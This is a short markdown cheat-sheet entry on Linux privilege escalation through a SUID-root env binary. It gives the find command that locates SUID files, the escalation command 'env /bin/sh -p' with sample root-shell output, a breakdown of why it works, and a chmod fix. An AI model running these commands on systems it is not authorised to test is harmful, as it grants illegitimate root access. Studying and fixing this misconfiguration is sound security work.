# SUID PrivEsc: env

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep env
```

Expected output:

```text
/usr/bin/env
```

# 2. Exploitation
the exploit/abuse command:

```bash
env /bin/sh -p
```

command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ env /bin/sh -p      <-- shell change

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the command: env /bin/sh -p

+ env -> Executes a program in a modified environment. Because the binary has the SUID bit set, it runs with root privileges (EUID=0).

+ /bin/sh -> Tells env to execute /bin/sh. Because the parent env process is SUID root, the spawned shell inherits elevated privileges.

+ -p -> Tells /bin/sh to preserve the effective user ID (EUID=0) instead of dropping privileges back to the normal user.

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /usr/bin/env
```
